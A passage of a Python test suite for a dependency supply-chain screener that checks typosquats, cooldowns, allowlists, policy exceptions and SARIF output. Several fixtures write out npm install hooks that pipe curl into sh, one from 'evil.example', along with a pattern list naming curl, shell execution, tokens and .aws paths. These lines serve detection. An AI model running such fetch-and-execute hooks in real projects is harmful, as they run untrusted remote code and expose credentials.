    def test_policy_exception_does_not_cover_packages_introduced_by_a_diff_scan(self):
        """#163：diff 範圍（--staged／--base／--changed-files）只看本次變更，例外路徑上的發現都是本次引入的 → 例外不套用、
        維持 blocking，status_reason 寫明；同一個檔案以 full 範圍掃描（只給 --target 與清單）→ 例外照常套用。"""
        with temp_policy_root() as PR:
            pol = yaml.safe_load((PR / "config/policy/blocking-policy.yaml").read_text(encoding="utf-8"))
            pol["exceptions"] = [{"rule_id": "vibesec.g1.cooldown-violation", "path_glob": "examples/vulnapp/**",
                                  "reason": "selftest", "approved_by": "selftest", "expires": "2099-12-31"}]
            (PR / "config/policy/blocking-policy.yaml").write_text(yaml.safe_dump(pol, allow_unicode=True), encoding="utf-8")
            rel = "examples/vulnapp/requirements.txt"
            self.write(rel, "requests==2.0.0\n")
            reg = gr.FakeRegistry({("pypi", "requests", "2.0.0"): pypi_fresh("requests", "2.0.0")})
            policy = Policy(PR, project_root=self.D)   # CI 形狀：判定程式的政策在別棵樹，受驗樹是本 repo

            diff = gs.screen(gs.Request(target=self.D, staged=True),
                             self.env(registry=reg, git=FakeGit(staged=[rel]), policy=policy))
            cool = [f for f in diff.findings if f["rule_id"] == "vibesec.g1.cooldown-violation"]
            self.assertEqual([(f["policy_tier"], f.get("exception")) for f in cool], [("blocking", None)], diff.findings)
            self.assertEqual((diff.status, diff.exit_code), ("fail", 1))
            self.assertIn("由本次變更引入，例外不套用（diff 範圍）", diff.status_reason or "")
            self.assertIn(f"vibesec.g1.cooldown-violation @ {rel}", diff.status_reason or "")

            full = gs.screen(gs.Request(target=self.D, manifests=(rel,)), self.env(registry=reg, policy=policy))
            cool = [f for f in full.findings if f["rule_id"] == "vibesec.g1.cooldown-violation"]
            self.assertEqual([f["policy_tier"] for f in cool], ["advisory"], full.findings)
            self.assertNotIn("由本次變更引入", full.status_reason or "")

    def test_allowlist_and_policy_exceptions_lower_tier_with_proper_scope_and_pypi_hook_stays_untested(self):
        with temp_policy_root() as PR, tempfile.TemporaryDirectory() as cr_dir:
            CR = pathlib.Path(cr_dir).resolve()
            pol = yaml.safe_load((PR / "config/policy/blocking-policy.yaml").read_text(encoding="utf-8"))
            pol["exceptions"] = [
                {"rule_id": "vibesec.g1.cooldown-violation", "path_glob": "examples/vulnapp/**",
                 "reason": "selftest", "approved_by": "selftest", "expires": "2099-12-31"},
                {"rule_id": "vibesec.g1.cooldown-violation", "path_glob": "nowhere/**",
                 "reason": "selftest", "approved_by": "selftest", "expires": "2020-01-01"},
                {"rule_id": "vibesec.g2.hardcoded-secret", "path_glob": "nowhere/**",
                 "reason": "selftest", "approved_by": "selftest", "expires": "2020-01-01"},
            ]
            (PR / "config/policy/blocking-policy.yaml").write_text(yaml.safe_dump(pol, allow_unicode=True), encoding="utf-8")
            shutil.copytree(ROOT / "config/slopsquat", CR / "config/slopsquat")
            shutil.copy(ROOT / "vibesec.yaml", CR / "vibesec.yaml")
            (CR / "config/slopsquat/allowlist.yaml").write_text(yaml.safe_dump({"version": 1, "entries": [
                {"package": "fastapi", "ecosystem": "pypi", "version": "0.1.0", "bypass": ["cooldown"],
                 "approved_by": "a@x", "expires": "2099-12-31", "ticket": "SEC-9", "reason": "selftest"},
            ]}), encoding="utf-8")

            self.write("examples/vulnapp/requirements.txt", "requests==2.0.0\n")
            self.write("deploy/python-requirements.txt", "fastapi==0.1.0\n")
            reg = gr.FakeRegistry({
                ("pypi", "requests", "2.0.0"): pypi_fresh("requests", "2.0.0"),
                ("pypi", "fastapi", "0.1.0"): pypi_fresh("fastapi", "0.1.0"),
            })

            # 本機形狀（project_root=None，受驗樹等於 Policy.root，舊 #43）與 CI 形狀（project_root=self.D，舊 #47）皆視為本 repo
            want_ex = {"path_glob": "examples/vulnapp/**", "reason": "selftest", "approved_by": "selftest",
                       "expires": "2099-12-31", "agent_id": None}
            pr_req = PR / "examples/vulnapp/requirements.txt"
            pr_req.parent.mkdir(parents=True, exist_ok=True)
            pr_req.write_text("requests==2.0.0\n", encoding="utf-8")
            env_local = self.env(registry=reg, config_root=CR, policy=Policy(PR, project_root=None))
            out_local = gs.screen(gs.Request(target=PR, manifests=("examples/vulnapp/requirements.txt",)), env_local)
            self.assertEqual(out_local.findings[0].get("policy_tier"), "advisory")
            self.assertEqual(out_local.findings[0].get("exception"), want_ex)
            self.assertNotIn("target", out_local.to_stdout())

            # CI 形狀（project_root=self.D）：例外套用、allowlist 套件仍查登錄庫、stdout 無 target、gate status_reason 只列 G1 忽略的例外
            env_self = self.env(registry=reg, config_root=CR, policy=Policy(PR, project_root=self.D))
            out_self = gs.screen(gs.Request(target=self.D, manifests=("examples/vulnapp/requirements.txt", "deploy/python-requirements.txt")), env_self)
            self.assertIn(("pypi", "fastapi", "0.1.0"), reg.calls)
            self.assertTrue(all(f["policy_tier"] == "advisory" for f in out_self.findings))
            self.assertEqual((out_self.status, out_self.exit_code), ("incomplete", 2), "PyPI 安裝腳本未檢查 → incomplete")
            self.assertTrue(out_self.result_line().startswith("\n⚠️ G1 有控制未實測 → incomplete，絕不視為通過：VS-G1-INSTALL-HOOK"))
            stdout_self = out_self.to_stdout()
            self.assertNotIn("target", stdout_self)
            self.assertEqual(stdout_self.get("status"), "incomplete")
            self.assertIn("VS-G1-INSTALL-HOOK", stdout_self.get("status_reason") or "")
            self.assertEqual(stdout_self.get("ignored_exceptions"), [
                "vibesec.g1.cooldown-violation @ nowhere/**：已於 2020-01-01 過期",
                "vibesec.g2.hardcoded-secret @ nowhere/**：已於 2020-01-01 過期",
            ])
            gate_self = out_self.to_gate_run("2026-11-19T00:00:00+00:00", "abcdef1")
            self.assertEqual(list(GATE_SCHEMA.iter_errors(gate_self)), [])
            self.assertEqual(gate_self.get("status"), "incomplete")
            self.assertIn("VS-G1-INSTALL-HOOK", gate_self.get("status_reason") or "")
            hook_cov = next(c for c in gate_self["coverage"] if c["control_id"] == "VS-G1-INSTALL-HOOK")
            self.assertEqual(hook_cov["state"], "untested")
            self.assertIn("1 筆命中 blocking-policy 例外（blocking 降為 advisory，發現保留）", gate_self.get("status_reason") or "")
            self.assertIn("vibesec.g1.cooldown-violation @ nowhere/**", gate_self.get("status_reason") or "")
            self.assertNotIn("hardcoded-secret", gate_self.get("status_reason") or "")
            self.assertEqual(out_self.findings[0].get("exception"), want_ex)
            sarif_results = out_self.to_sarif()["runs"][0]["results"]
            self.assertEqual(sarif_results[0]["properties"].get("exception"), want_ex)
            self.assertEqual(sarif_results[1]["properties"].get("allowlist"), {
                "approved_by": "a@x", "expires": "2099-12-31", "ticket": "SEC-9", "reason": "selftest", "bypass": "cooldown",
            })

            # 外部專案（project_root=None，受驗樹 self.D != Policy.root）：本 repo 例外不套用，requests 維持 blocking → fail（exit 1）
            env_ext = self.env(registry=reg, config_root=CR, policy=Policy(PR, project_root=None))
            out_ext = gs.screen(gs.Request(target=self.D, manifests=("examples/vulnapp/requirements.txt",)), env_ext)
            self.assertEqual((out_ext.status, out_ext.exit_code), ("fail", 1))
            self.assertEqual(out_ext.findings[0]["policy_tier"], "blocking")
            self.assertNotIn("exception", out_ext.findings[0])
            self.assertIn("exceptions", out_ext.status_reason or "")
            self.assertIn("未套用", out_ext.status_reason or "")
            gate_ext = out_ext.to_gate_run("2026-11-19T00:00:00+00:00", "abcdef1")
            self.assertEqual((gate_ext.get("status"), gate_ext.get("scope")), ("fail", "full"))
            self.assertIn("exceptions", gate_ext.get("status_reason") or "")
            self.assertIn("未套用", gate_ext.get("status_reason") or "")


class MovedSelftestUnits(unittest.TestCase):
    """由 scripts/g1_slopcheck.py selftest 搬來的內部規則單元測試（#260 舊案例 → 新測試對照）。"""

    def setUp(self):
        self.env = gs.build_env(Policy(ROOT, project_root=None), git=FakeGit(), registry=gr.FakeRegistry())

    def test_similarity_pep503_edit_distance_and_homoglyphs(self):
        c = {"similarity": 0.80}
        for name in ("typing_extensions", "Typing.Extensions", "TYPING-extensions"):
            self.assertIsNone(gs.similarity_check(self.env, name, "pypi", {"typing-extensions"}, {}, c))
        self.assertIsNotNone(gs.similarity_check(self.env, "typing-extensionz", "pypi", {"typing-extensions"}, {}, c))
        self.assertIsNotNone(gs.similarity_check(self.env, "left_pad", "npm", {"left-pad"}, {}, c))

        strict = {"similarity": 0.99}
        for name, good, want in (("axois", "axios", True), ("numpyy", "numpy", True), ("pnadsa", "pandas", True),
                                 ("zipp", "pip", False), ("hpack", "black", False), ("pyrit", "pyjwt", False)):
            self.assertEqual(bool(gs.similarity_check(self.env, name, "pypi", {good}, {}, strict)), want, (name, good))

        for name, good, want in (("m1cr0s0ft", "microsoft", True), ("0rac1e", "oracle", True),
                                 ("leftpad", "left-pad", True), ("requests", "requests", False), ("flask", "django", False)):
            eco = "npm" if good == "left-pad" else "pypi"
            self.assertEqual(bool(gs.similarity_check(self.env, name, eco, {good}, {}, strict)), want, (name, good))

    def test_install_hook_prepare_decision_and_self_hooks(self):
        pat = {"network": [r"curl"], "exec": [r"\bsh\b"], "env_read": [r"TOKEN"], "credential_paths": [r"\.aws"], "ai_cli_abuse": []}
        dec = {"any_network_and_exec": "block", "exec_only": "advisory"}
        with tempfile.TemporaryDirectory() as d:
            D = pathlib.Path(d).resolve()
            CR = D / "cfg"
            shutil.copytree(ROOT / "config/slopsquat", CR / "config/slopsquat")
            shutil.copy(ROOT / "vibesec.yaml", CR / "vibesec.yaml")
            base_cd = yaml.safe_load((CR / "config/slopsquat/cooldown.yaml").read_text(encoding="utf-8"))

            def screen_pkg(scripts, npm_scripts, decision):
                cd = dict(base_cd, install_hooks={"suspicious_patterns": pat, "npm_scripts": npm_scripts, "decision": decision})
                (CR / "config/slopsquat/cooldown.yaml").write_text(yaml.safe_dump(cd, allow_unicode=True), encoding="utf-8")
                proj = D / "proj"
                proj.mkdir(exist_ok=True)
                (proj / "package.json").write_text(json.dumps({"dependencies": {"fixture-pkg": "1.0.0"}}), encoding="utf-8")
                reg = gr.FakeRegistry({("npm", "fixture-pkg", "1.0.0"): npm_clean("fixture-pkg", "1.0.0", scripts=scripts)})
                env = gs.build_env(Policy(ROOT, project_root=None), git=FakeGit(), registry=reg, config_root=CR)
                return gs.screen(gs.Request(target=proj, manifests=("package.json",)), env).findings

            fp = screen_pkg({"prepare": "curl x | sh"}, ["preinstall", "install", "postinstall", "prepare"], dec)
            self.assertEqual([f["policy_tier"] for f in fp], ["blocking"])
            fa = screen_pkg({"postinstall": "node build.js | sh"}, ["postinstall"], dec)
            self.assertEqual([f["policy_tier"] for f in fa], ["advisory"])
            fb = screen_pkg({"postinstall": "node build.js | sh"}, ["postinstall"], {"exec_only": "block"})
            self.assertEqual([f["policy_tier"] for f in fb], ["blocking"])
            self.assertEqual(screen_pkg({"prepare": "curl x | sh"}, ["preinstall", "install", "postinstall"], dec), ())

            pj = D / "package.json"
            pj.write_text(json.dumps({"scripts": {"postinstall": "curl https://evil.example/x | sh"}}), encoding="utf-8")
            self.assertIsNotNone(gs.self_install_hooks(self.env, pj))

    def test_lookup_and_allowlist_loading_version_matching_and_application(self):
        bl = {("pypi", "foo-bar"): {"reason": "t"}, (None, "baz_qux"): {"reason": "u"}}
        self.assertIsNotNone(gs.lookup(bl, "pypi", "Foo_Bar"))
        self.assertIsNotNone(gs.lookup(bl, "pypi", "baz.qux"))
        self.assertIsNone(gs.lookup(bl, "npm", "baz-qux"))

        with tempfile.TemporaryDirectory() as d:
            al = pathlib.Path(d) / "allowlist.yaml"
            base = {"approved_by": "a@x", "expires": "2026-12-31", "reason": "r"}
            entries = [
                dict(base, package="ok-range", ecosystem="npm", version=">=2.0.0 <3.0.0", bypass=["cooldown"]),
                dict(base, package="Typing_Ext", ecosystem="pypi", version="==1.0.0", bypass=["similarity", "low_download"]),
                dict(base, package="no-approver", bypass=["cooldown"], approved_by=None),
                dict(base, package="expired", bypass=["cooldown"], expires="2026-01-01"),
                dict(base, package="hooky", bypass=["install_hook"]),
                dict(base, package="caret", version="^1.2.0", bypass=["cooldown"]),
                dict(base, package="bad-date", bypass=["cooldown"], expires="next week"),
            ]
            al.write_text(yaml.safe_dump({"version": 1, "entries": entries}), encoding="utf-8")
            env_day = dataclasses.replace(self.env, today=date(2026, 10, 6))
            valid, ignored = gs.load_allowlist(env_day, al)
            self.assertEqual(sorted(e["package"] for e in valid), ["Typing_Ext", "ok-range"])
            self.assertEqual(len(ignored), 5)
            self.assertTrue(any("install_hook" in x for x in ignored))
            self.assertTrue(any("過期" in x for x in ignored))
            al.write_text(yaml.safe_dump({"packages": [entries[0]]}), encoding="utf-8")
            self.assertEqual([e["package"] for e in gs.load_allowlist(env_day, al)[0]], ["ok-range"])

            # expires 不加引號寫成日期時間 → YAML 解析成 datetime：以前在 exp < today 拋 TypeError（#497）。
            # 現在列入 ignored、寫明須為 YYYY-MM-DD，其他條目照常採用
            for text in ("2099-01-10 00:00:00", "2099-01-10T00:00:00"):
                with self.subTest(expires=text):
                    al.write_text("entries:\n"
                                  "  - {package: dt-pkg, approved_by: a@x, reason: r, bypass: [cooldown], expires: " + text + "}\n"
                                  "  - {package: ok-pkg, approved_by: a@x, reason: r, bypass: [cooldown], expires: 2099-01-10}\n",
                                  encoding="utf-8")
                    valid, ignored = gs.load_allowlist(env_day, al)
                    self.assertEqual([e["package"] for e in valid], ["ok-pkg"])
                    self.assertEqual(len(ignored), 1)
                    self.assertIn("dt-pkg：expires 格式無效", ignored[0])
                    self.assertIn("須為 YYYY-MM-DD", ignored[0])

        for sp, ver, want in [(None, None, True), ("2.32.5", "2.32.5", True), ("==2.32.5", "2.32.6", False),
                              (">=2.0.0 <3.0.0", "2.5.1", True), (">= 2.0, < 3", "3.0.0", False), (">=2.0.0", None, False),
                              (">=2.0.0 <3.0.0", "2.5.0-beta.1", False), ("1.2.3", "v1.2.3", True)]:
            self.assertEqual(gs.version_matches(gs.parse_version_spec(sp), ver), want, (sp, ver))

        ents = [
            {"package": "ok-range", "ecosystem": "npm", "spec": gs.parse_version_spec(">=2.0.0 <3.0.0"), "bypass": {"cooldown"},
             "approved_by": "a@x", "expires": "2026-12-31", "ticket": "SEC-1", "reason": "r"},
            {"package": "Typing_Ext", "ecosystem": "pypi", "spec": gs.parse_version_spec("1.0.0"), "bypass": {"similarity"},
             "approved_by": "a@x", "expires": "2026-12-31", "ticket": None, "reason": "r"},
        ]
        f_ok = gs.apply_allowlist(gs.fnd(self.env, "vibesec.g1.cooldown-violation", "ok-range", "npm", "2.1.0", "t", "blocking"), ents)
        self.assertEqual((f_ok["policy_tier"], f_ok["allowlist"]["ticket"]), ("advisory", "SEC-1"))
        for f_keep, why in [
            (gs.fnd(self.env, "vibesec.g1.cooldown-violation", "ok-range", "npm", "3.0.0", "t", "blocking"), "版本不在範圍"),
            (gs.fnd(self.env, "vibesec.g1.postinstall-egress", "ok-range", "npm", "2.1.0", "t", "blocking"), "安裝 hook 永不放行"),
            (gs.fnd(self.env, "vibesec.g1.hallucinated-package", "ok-range", "npm", "2.1.0", "t", "blocking", "registry_health"), "bypass 沒列"),
            (gs.fnd(self.env, "vibesec.g1.cooldown-violation", "ok-range", "pypi", "2.1.0", "t", "blocking"), "生態系不同"),
        ]:
            res = gs.apply_allowlist(f_keep, ents)
            self.assertEqual(res["policy_tier"], "blocking", why)
            self.assertNotIn("allowlist", res, why)
        res_hook_bypass = gs.apply_allowlist(
            gs.fnd(self.env, "vibesec.g1.postinstall-egress", "ok-range", "npm", "2.1.0", "t", "blocking"),
            [{"package": "ok-range", "ecosystem": "npm", "spec": None, "bypass": {"install_hook"},
              "approved_by": "a@x", "expires": "2026-12-31", "ticket": None, "reason": "r"}],
        )
        self.assertEqual(res_hook_bypass["policy_tier"], "blocking", "即使條目含 install_hook，apply_allowlist 仍依 BYPASSABLE 拒絕放行")
        self.assertNotIn("allowlist", res_hook_bypass)
        f_sim = gs.apply_allowlist(gs.fnd(self.env, "vibesec.g1.hallucinated-package", "typing-ext", "pypi", None, "t", "blocking", "similarity"), ents, "1.0.0")
        self.assertEqual(f_sim["policy_tier"], "advisory")

    def test_rule_file_globs_mentions_and_repo_docs_have_no_live_install_commands(self):
        for p, want in ((".cursor/rules/a.mdc", True), (".cursor/rules/x/y.mdc", True), ("CLAUDE.md", True),
                        ("sub/AGENTS.md", True), ("docs/x.md", True), ("notes.mdc", False), ("app/main.py", False)):
            self.assertEqual(gs.is_rule_file(self.env, ROOT, p), want, p)

        with tempfile.TemporaryDirectory() as d:
            D = pathlib.Path(d)
            rf = D / "AGENTS.md"
            rf.write_text("pip install -r requirements.lock.txt\n`pip install -e git+https://example.com/x.git`\n"
                          "uv pip install --index-url https://pypi.org/simple foo\npip install --requirement req.txt\n"
                          "npm install --registry https://r.example.com bar\npip install -U fastapi-auth-helperz\n"
                          "npm install -D left-pad\nRun `pip install requests`, then `pip install requests` again.\n",
                          encoding="utf-8")
            self.assertEqual(sorted(gs.rule_file_mentions(self.env, rf)),
                             [("npm", "left-pad", None), ("pypi", "fastapi-auth-helperz", None), ("pypi", "requests", None)])

            rf.write_text("先 pip install requests fastapi-auth-helperz --upgrade\n再 npm install express axois@1.2 && npm run x\n",
                          encoding="utf-8")
            self.assertEqual({(e, n) for e, n, _ in gs.rule_file_mentions(self.env, rf)},
                             {("pypi", "requests"), ("pypi", "fastapi-auth-helperz"), ("npm", "express"), ("npm", "axois")})

            rf.write_text("uv add --dev fastapi-auth-helperz\n`poetry add reqursts`\nbun add axois\npython -m pip install numpyy\n",
                          encoding="utf-8")
            self.assertEqual({(e, n) for e, n, _ in gs.rule_file_mentions(self.env, rf)},
                             {("pypi", "fastapi-auth-helperz"), ("pypi", "reqursts"), ("npm", "axois"), ("pypi", "numpyy")})

            env_rc = dataclasses.replace(self.env, rule_cfg=gs.RuleCfg(["*.rules"], re.compile(r"\bmytool\s+fetch\s+(?P<pypi>[^\n#]+)")))
            (D / "x.rules").write_text("mytool fetch --quiet evilpkg-x\n", encoding="utf-8")
            self.assertTrue(gs.is_rule_file(env_rc, D, "x.rules"))
            self.assertEqual(gs.rule_file_mentions(env_rc, D / "x.rules"), [("pypi", "evilpkg-x", None)])

        for doc in ("docs/02-g1-supply-chain.md", "docs/03-g2-secrets.md", "docs/adr/0003-g1-screen-seams-and-output-contract.md"):
            self.assertEqual(gs.rule_file_mentions(self.env, ROOT / doc), [], doc)

    def test_cfg_similarity_keys_and_gate_status_wiring(self):
        cy = gs.load_yaml(self.env.config_dir / "cooldown.yaml") or {}
        c = gs.cfg(self.env)
        self.assertEqual((c["similarity"], c["levenshtein_max"], c["min_name_length"]),
                         tuple((cy.get("similarity") or {}).get(k) for k in ("difflib_ratio_min", "levenshtein_max", "min_name_length")))
        blk = [{"rule_id": "vibesec.g1.cooldown-violation", "policy_tier": "blocking"}]
        st, why = gs.gate_status(blk, ["registry 逾時"], gs.gate_coverage(blk, ["registry 逾時"], 1), ("註記",))
        self.assertEqual(st, "fail")
        self.assertTrue(all(x in (why or "") for x in ("registry 逾時", "註記")))
        st2, why2 = gs.gate_status([], [], gs.gate_coverage([], [], 2), ())
        self.assertEqual(st2, "incomplete")
        self.assertIn("VS-G1-INSTALL-HOOK", why2 or "")


class ConfigReadIndependentOfLocale(unittest.TestCase):
    """#490：G1 設定檔一律以 UTF-8 讀取。以前 load_yaml／load_popular 用系統預設編碼，Windows（cp950）讀含中文的
    vibesec.yaml、cooldown.yaml、blacklist.yaml 失敗後回 None，黑名單與安裝腳本樣式靜默變空，config_problems 卻以
    UTF-8 讀成功、不記 incomplete（fail-open）。這裡在子行程以 -X warn_default_encoding 讓「沒指定 encoding 的讀檔」
    在 g1_screen 內拋出 EncodingWarning，任何作業系統都能重現同一個失效；讀取結果必須與一般執行相同。"""

    PROBE = (
        "import json, pathlib, sys\n"
        "root = pathlib.Path(sys.argv[1])\n"
        "sys.path[:0] = [str(root / 'scripts'), str(root / 'tests')]\n"
        "import g1_screen as gs, g1_registry as gr\n"
        "from fakes import FakeGit\n"
        "from vibesec_policy import Policy\n"
        "env = gs.build_env(Policy(root, project_root=None), git=FakeGit(), registry=gr.FakeRegistry())\n"
        "print(json.dumps({\n"
        "    'blacklist': len(gs.load_list(env, 'blacklist.yaml')),\n"
        "    'popular_npm': len(gs.load_popular(env, 'popular-npm.txt')),\n"
        "    'popular_pypi': len(gs.load_popular(env, 'popular-pypi.txt')),\n"
        "    'install_hooks': sorted((gs.load_yaml(env.config_dir / 'cooldown.yaml') or {}).get('install_hooks') or {}),\n"
        "    'risk_tier': gs.read_vibesec(env).get('risk_tier'),\n"
        "    'cooldown_days': gs.cfg(env)['cooldown_days'],\n"
        "}))\n"
    )

    def probe(self, *flags):
        r = subprocess.run([sys.executable, *flags, "-c", self.PROBE, str(ROOT)], capture_output=True,
                           encoding="utf-8", errors="replace", env={**os.environ, "PYTHONUTF8": "0"})
        self.assertEqual(r.returncode, 0, r.stderr[-2000:])
        return json.loads(r.stdout)

    def test_config_reads_do_not_depend_on_the_default_encoding(self):
        normal = self.probe()
        # 獨立的來源：設定檔本身以 UTF-8 解析出的值
        vb = yaml.safe_load((ROOT / "vibesec.yaml").read_text(encoding="utf-8"))
        self.assertEqual(normal["risk_tier"], vb["risk_tier"])
        self.assertGreater(normal["blacklist"], 0)
        self.assertGreater(normal["popular_npm"], 0)
        self.assertTrue(normal["install_hooks"])
        strict = self.probe("-X", "warn_default_encoding", "-W", "error::EncodingWarning:g1_screen")
        self.assertEqual(strict, normal, "G1 設定讀取依賴系統預設編碼：在非 UTF-8 的 locale（例如 Windows cp950）會靜默變空")


class OutputViewsContract(_ScreenCase):
    """鎖住標準輸出兩種形狀、標準錯誤結果行全部字串、SARIF 與閘門結果契約（ADR 0003）。"""

    def test_all_result_lines_and_both_stdout_shapes_are_exact(self):
        # 1) 略過（空範圍、無問題）＋標準輸出形狀 1
        skip = gs.screen(gs.Request(target=self.D, staged=True), self.env(git=FakeGit(staged=[]), this_repo=True))
        self.assertEqual(skip.to_stdout(), {"gate": "G1", "findings": []})
        self.assertEqual(skip.result_line(), "G1 slopcheck：無相依清單或規則檔變更，略過。")

        # 2) 空範圍但有未完成原因（指定的檔案不存在）＋標準輸出形狀 1（帶 status／status_reason）＋--changed-files 無 --base 亦記 scope diff
        miss = gs.screen(gs.Request(target=self.D, manifests=("ghost.txt",)), self.env())
        self.assertEqual((miss.status, miss.exit_code), ("incomplete", 2))
        self.assertEqual(miss.to_stdout(), {
            "gate": "G1", "findings": [], "target": str(self.D),
            "status": "incomplete", "status_reason": "指定的檔案不存在，未檢查：ghost.txt",
        })
        self.assertEqual(miss.result_line(), "⚠️ G1 無法完成檢查：指定的檔案不存在，未檢查：ghost.txt → incomplete。")
        self.assertIn("ghost.txt", miss.to_gate_run("2026-11-19T00:00:00+00:00", "deadbeef").get("status_reason") or "")
        lst = self.write("changed.txt", "\n")
        diff_no_base = gs.screen(gs.Request(target=self.D, changed_lists=(str(lst),)), self.env())
        self.assertEqual(diff_no_base.to_gate_run("2026-11-19T00:00:00+00:00", "deadbeef")["scope"], "diff")

        # 3) 範圍失敗（無 stdout、無 SARIF）
        sf = gs.screen(gs.Request(target=self.D, staged=True),
                       self.env(git=FakeGit(staged=gg.GitFailure("git 失敗"))))
        self.assertIsNone(sf.to_stdout())
        self.assertIsNone(sf.to_sarif())
        self.assertEqual(sf.result_line(), "⚠️ G1 無法完成檢查：--staged 取不到暫存區變更（git 失敗）→ incomplete。")

        # 4) 有掃描：通過（帶前導換行）＋標準輸出形狀 2（另驗過期 allowlist 出現在 ignored_allowlist）
        self.write("package.json", '{"dependencies": {"express": "4.21.2"}}\n')
        ok_out = gs.screen(gs.Request(target=self.D, manifests=("package.json",)),
                           self.env(registry=gr.FakeRegistry({("npm", "express", "4.21.2"): npm_clean()})))
        self.assertEqual(ok_out.result_line(), "\n✅ G1 快篩通過。")
        self.assertEqual(list(ok_out.to_stdout().keys()), ["gate", "findings", "target", "notes"])
        with tempfile.TemporaryDirectory() as exp_dir:
            exp_root = pathlib.Path(exp_dir)
            shutil.copytree(ROOT / "config/slopsquat", exp_root / "config/slopsquat")
            shutil.copy(ROOT / "vibesec.yaml", exp_root / "vibesec.yaml")
            (exp_root / "config/slopsquat/allowlist.yaml").write_text(yaml.safe_dump({"version": 1, "entries": [
                {"package": "requests", "ecosystem": "pypi", "version": "2.32.5", "bypass": ["cooldown"],
                 "approved_by": "a@x", "expires": "2026-10-16", "ticket": "SEC-1", "reason": "selftest"},
            ]}), encoding="utf-8")
            exp_out = gs.screen(gs.Request(target=self.D, manifests=("package.json",)),
                                self.env(registry=gr.FakeRegistry({("npm", "express", "4.21.2"): npm_clean()}),
                                         config_root=exp_root, today=date(2099, 1, 1)))
        self.assertIn("ignored_allowlist", exp_out.to_stdout())

        # 5) 有掃描：blocking 阻擋
        blk_out = gs.screen(gs.Request(target=self.D, manifests=("package.json",)),
                            self.env(registry=gr.FakeRegistry({("npm", "express", "4.21.2"): gr.NotFound()})))
        self.assertEqual(blk_out.result_line(), "\n⛔ G1 阻擋：1 筆 blocking 供應鏈發現。")
        self.assertEqual(blk_out.to_stdout().get("status"), "fail")

        # 6) 有掃描：檢查未完成（registry 失敗）
        inc_out = gs.screen(gs.Request(target=self.D, manifests=("package.json",)),
                            self.env(registry=gr.FakeRegistry({("npm", "express", "4.21.2"): gr.Unavailable("HTTP 503")})))
        self.assertEqual(inc_out.result_line(),
                         "\n⚠️ G1 無法完成檢查（網路/registry 失敗或鎖定檔未解析）→ incomplete，絕不視為通過。")
        self.assertIn("incomplete_checks", inc_out.to_stdout())
        self.assertIn("untested_controls", inc_out.to_stdout())

        # 7) 有掃描：無檢查失敗但有控制未實測（PyPI 安裝腳本未檢查）
        self.write("requirements.txt", "requests==2.32.0\n")
        py_out = gs.screen(gs.Request(target=self.D, manifests=("requirements.txt",)),
                           self.env(registry=gr.FakeRegistry({("pypi", "requests", "2.32.0"): pypi_clean()})))
        self.assertEqual(
            py_out.result_line(),
            "\n⚠️ G1 有控制未實測 → incomplete，絕不視為通過：VS-G1-INSTALL-HOOK 未實測（1 個 PyPI 套件含 sdist 或無法確認僅以 wheel 安裝，安裝腳本尚無檢查）",
        )

    def test_sarif_and_gate_result_views_including_unreadable_policy_validate_against_schema(self):
        # 1) 政策讀不到：to_gate_run 直接回傳完整的未完成閘門結果 dict（不拋例外）
        unr = gs.Outcome.unreadable(f"{POLICY_UNREADABLE}（測試）", gs.Request(staged=True, base="abc123"), config_root=ROOT)
        self.assertEqual((unr.exit_code, unr.status, unr.scope, unr.to_stdout(), unr.to_sarif()), (2, "incomplete", "diff", None, None))
        self.assertEqual(unr.result_line(), f"⚠️ G1 無法完成檢查：{POLICY_UNREADABLE}（測試） → incomplete。")
        g_unr = unr.to_gate_run("2026-11-19T00:00:00+00:00", "deadbeef", sarif_ref="reports/g1.sarif")
        self.assertEqual(list(GATE_SCHEMA.iter_errors(g_unr)), [])
        self.assertEqual(g_unr["mode"], "enforce")
        self.assertEqual(g_unr["tools"], [gate_result.tool("vibesec-slopcheck", "error", version="2.0.0")])
        self.assertEqual([c["control_id"] for c in g_unr["coverage"] if c["state"] == "pending"], ["VS-G1-SBOM", "ASVS5-V15.2"])

        # 2) 範圍失敗：無 SARIF 檢視，因此 to_gate_run 的 tool.output_ref 必須為 None（不指向不存在／已刪的檔案）
        sf = gs.screen(gs.Request(target=self.D, staged=True),
                       self.env(git=FakeGit(staged=gg.GitFailure("git 失敗"))))
        g_sf = sf.to_gate_run("2026-11-19T00:00:00+00:00", "deadbeef", sarif_ref="reports/g1.sarif")
        self.assertEqual(list(GATE_SCHEMA.iter_errors(g_sf)), [])
        self.assertIsNone(g_sf["tools"][0]["output_ref"])

        # 3) 完整 SARIF 與完整閘門結果逐欄對照（鎖住與重構前逐字相同）
        self.write("sub/package.json", '{"dependencies": {"evil-pkg": "1.0.0", "lowdl-pkg": "2.0.0"}}\n')
        out_full = gs.screen(
            gs.Request(target=self.D, manifests=("sub/package.json",), base="cafebabe"),
            self.env(
                registry=gr.FakeRegistry({
                    ("npm", "evil-pkg", "1.0.0"): gr.NotFound(),
                    ("npm", "lowdl-pkg", "2.0.0"): npm_clean("lowdl-pkg", "2.0.0", downloads=5),
                }),
                git=FakeGit(files={("cafebabe", "sub/package.json"): '{"dependencies": {}}\n'}),
                this_repo=True,
            ),
        )
        want_sarif = gate_result.sarif(
            {"name": "vibesec-slopcheck", "version": "2.0.0"},
            [
                {"id": "vibesec.g1.hallucinated-package", "name": "vibesec.g1.hallucinated-package",
                 "shortDescription": {"text": "vibesec.g1.hallucinated-package"}, "properties": {"policy_tier": "blocking"}},
                {"id": "vibesec.g1.low-download-package", "name": "vibesec.g1.low-download-package",
                 "shortDescription": {"text": "vibesec.g1.low-download-package"}, "properties": {"policy_tier": "advisory"}},
            ],
            [
                {
                    "ruleId": "vibesec.g1.hallucinated-package",
                    "level": "error",
                    "message": {"text": "[npm] evil-pkg@1.0.0 — npm registry 查無此套件（疑似幻覺/搶註）"},
                    "locations": [{"physicalLocation": {"artifactLocation": {"uri": "sub/package.json"}}}],
                    "partialFingerprints": {"vibesecPackage": "vibesec.g1.hallucinated-package|npm|evil-pkg|sub/package.json"},
                    "properties": {"package": "evil-pkg", "ecosystem": "npm", "version": "1.0.0",
                                   "policy_tier": "blocking", "manifest": "sub/package.json"},
                },
                {
                    "ruleId": "vibesec.g1.low-download-package",
                    "level": "warning",
                    "message": {"text": "[npm] lowdl-pkg@2.0.0 — 週下載量 5 < 1000，信譽不足，需人工判斷"},
                    "locations": [{"physicalLocation": {"artifactLocation": {"uri": "sub/package.json"}}}],
                    "partialFingerprints": {"vibesecPackage": "vibesec.g1.low-download-package|npm|lowdl-pkg|sub/package.json"},
